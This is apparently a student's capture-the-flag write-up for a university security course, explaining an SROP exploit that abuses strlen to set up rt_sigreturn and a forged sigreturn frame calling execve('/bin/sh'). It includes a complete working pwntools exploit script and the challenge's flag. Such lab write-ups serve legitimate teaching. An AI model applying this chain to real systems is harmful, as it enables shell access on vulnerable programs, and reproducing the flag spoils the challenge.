![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/d16a8b97-e57f-4eee-9b72-400599b88209)

## Planning the exploit

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/8d0a69a0-e8f3-474b-9ecb-94c76201d0fc)

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/a717b323-6018-4f5d-91da-b1be945ef446)

Looking at the footholds we're given here, it seems like there's really nothing stopping us from performing a `ret2libc` exploit by leaking the GOT using `printf`.  However, SROP is super cool so I'll do that instead.

We have a `syscall`, and we have an overflow.  Aside from that, we really only need a way to populate `RAX`.  There aren't any obvious ROP gadgets that would help us here, but if you look closely, we can abuse that call to `strlen`.  The value of `rt_sigreturn` is 15.  By calling `strlen` on a string of length 15, we are moving that value into `rax` since the return value of `libc` functions almost always get stored in `rax`.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/c2172294-31f8-4089-bb40-c8cee6bdc42d)

Thankfully, there are plenty of strings to choose from.  As long as we find one that has a length of 15 *or more*, we can use it.  The string I chose to use has a length of 27, so by calling `strlen` with the parameter set to the address of that string plus 12, it will ignore the previous 12 bytes and return 15.

After that, it's just a matter of building our sigreturn frame in such a way that we accomplish the following:

```
rax = 59 (SYS_execve)
rdi = "/bin/sh"
rip = syscall
```

## Writing the exploit

```py
#!/usr/bin/env python3

from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
context.update(os='linux', arch='amd64')
e = ELF(args.BIN)

if args.LIBC:
    libc = ELF(args.LIBC)
else:
    libc = e.libc

r = ROP(e)

gs = '''
b *0x4012e0
continue
'''

RHOST = ''
RPORT = ''

def start():
    if args.GDB:
        return gdb.debug(e.path, gdbscript=gs)
    elif args.REMOTE:
        return remote("cse4850-srop-1.chals.io", 443, ssl=True, sni="cse4850-srop-1.chals.io")
    else:
        return process(e.path)
p = start()

# Fun stuff goes here
syscall = 0x4012e0

chain = cyclic(16)
chain += p64(r.find_gadget(['pop rdi', 'ret'])[0])
chain += p64(0x400318 + 12) # string of length 15 (rt_sigreturn)
chain += p64(e.sym['strlen'])
chain += p64(syscall)

frame = SigreturnFrame()
frame.rip = syscall
frame.rax = 59
frame.rdi = next(e.search(b'/bin/sh\0'))

chain += bytes(frame)

p.sendline(chain)

p.interactive()
```

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/93ff39ba-f2bf-4a9c-9d35-16d9e405280e)

**flag{ev3ry1_G0t_th3iR_cHains_2br3aK}**
